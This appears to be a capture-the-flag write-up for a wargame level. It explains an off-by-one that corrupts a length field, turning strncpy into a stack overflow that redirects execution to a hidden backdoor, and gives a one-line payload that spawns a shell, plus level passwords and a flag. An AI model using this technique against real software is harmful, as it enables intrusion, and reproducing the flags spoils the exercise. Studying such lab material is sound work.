## Access for level09
```
fjAwpJNs2vvkFLRebEvAQ2hFZ4uQBWfHRsP62d8S
```

## Explanation

The program define these structure to store msg and username
```c
typedef struct s_form
{
    char msg[140];
    char username[40];
    int len;
} t_form;
```

The program also defines two functions that read user input. The first one reads the username using `fgets()` and stores it in `form->username`. However, it then uses a for loop that copies one extra byte.

The second function uses `strncpy()` to copy `form->len` bytes from the input into `form->msg`.

By exploiting the extra byte copied in the first function, we can overwrite `form->len`, allowing us to create a buffer overflow in the `strncpy()` call.

This lets us copy up to 255 bytes into `form->msg`, even though the buffer is only `140 bytes long`.

There’s also a `secret_backdoor()` function present in the binary, which executes `system()` with user input as its argument — but it’s not called anywhere in the normal program flow.

Using the buffer overflow described above, we can overwrite the return address to redirect execution to `secret_backdoor()` and gain command execution.

## Exploitation 

- Offset is 200
- Address of `secret_backdoor` is 0x55555555488c

```
(printf '%.40d\xff\n%.200d\x8c\x48\x55\x55\x55\x55\x00\x00\n/bin/sh\n'; cat) | ./level09
```

## Flag for end
```
Level Pass: j4AunAPDXaJxxWjYEUxpanmvSgRDV3tpA5BEaBuE
```
